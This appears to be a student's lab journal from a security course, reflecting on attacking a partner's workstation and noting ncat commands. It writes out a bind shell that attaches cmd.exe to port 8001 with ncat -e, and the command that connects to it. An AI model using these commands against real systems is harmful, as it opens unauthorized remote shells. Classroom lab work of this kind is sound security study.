1. What did you like the most and least about these labs?
Both of these labs were interactive and it required us to attack the other person's workstation which made the labs a hands-on experience. For example, being able to see what was happening on the other user's computer was helpful as well as interesting to view. 
2. What additional questions do you have?
Could I still attack the system in this way if the firewall was enabled? 
3. Create a tech journal on using ncat to obtain a shell, exfiltrate data.


Obtaining shell and exfiltration
Target runs the command ncat -l 8001 -e cmd.exe -v which allows Alice to listen in on anything that enters in through port 8001. 
The attack knows they are in if they see something that looks like this: 
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

Attacker connects to shell with ncat X.X.X.X 8001. After they connect they are able to see the hostname, IP address, and any other network configuration information on the target's computer.
 
 
